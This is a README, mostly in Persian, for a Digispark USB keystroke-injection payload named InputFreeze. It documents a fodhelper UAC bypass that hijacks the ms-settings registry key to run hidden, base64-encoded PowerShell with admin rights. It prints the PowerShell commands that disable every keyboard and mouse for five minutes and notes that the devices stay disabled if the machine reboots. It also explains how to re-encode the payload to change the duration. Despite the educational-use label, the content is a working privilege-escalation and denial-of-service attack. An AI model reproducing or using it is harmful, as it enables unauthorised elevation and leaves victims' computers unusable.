# InputFreeze.ino

> ⚠️ **INPUT BLOCKER — EDUCATIONAL USE ONLY. TEST ON A VM.**
> Really disables **all keyboards and mice for 5 minutes**, then auto re-enables.
> No UAC prompt (fodhelper bypass). Requires English (US) layout.

پی‌لود دیجی‌اسپارک که با **fodhelper bypass** یک PowerShell ادمین مخفی اجرا می‌کند که همه‌ی کیبوردها و موس‌ها را **به‌مدت ۵ دقیقه disable** و بعد **خودکار enable** می‌کند — بدون هیچ تأیید UAC.

---

## 🎯 کاری که انجام می‌دهد

1. `reg add` → hijack `ms-settings` → مقدار: `powershell -w h -enc <base64>`
2. `reg add` → `DelegateExecute` خالی
3. `fodhelper.exe` → auto-elevate → PowerShell مخفی اجرا می‌شود:

```powershell
Get-PnpDevice -Class Keyboard,Mouse | Disable-PnpDevice -Confirm:$false
sleep 300
Get-PnpDevice -Class Keyboard,Mouse | Enable-PnpDevice -Confirm:$false
```

4. `reg delete` → پاک‌سازی کلید

---

## ⏱️ رفتار

- **بعد از اجرا:** همه‌ی کیبوردها (شامل داخلی لپ‌تاپ و خود دیجی‌اسپارک) و موس‌ها disable می‌شوند → سیستم کاملاً غیرقابل استفاده
- **بعد از ۳۰۰ ثانیه (۵ دقیقه):** همه خودکار enable می‌شوند
- اگر سیستم ری‌استارت شود، دستگاه‌ها تا enable دستی در Device Manager غیرفعال می‌مانند ⚠️

---

## 🔧 تغییر مدت‌زمان

`sleep 300` را در PowerShell عوض کن و base64 را دوباره بساز:

```powershell
[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('COMMAND'))
```

سپس `PS_B64` بالای فایل را جایگزین کن.

---

## 🛡️ غیرفعال کردن اجرا

```cpp
// runDlg("fodhelper.exe");
```

---

## 📚 فایل‌های مرتبط

- `InputFreeze_AnyLanguage/` — نسخه‌ی همه‌ی زبان‌ها
- `LockWorkstation/` — نسخه‌ی ساده (Win+L spam)
- `DIGIKEYBOARD_GUIDE.md` — راهنمای کامل DigiKeyboard

---

**فقط برای آموزش — استفاده‌ی غیرمجاز غیرقانونی است**
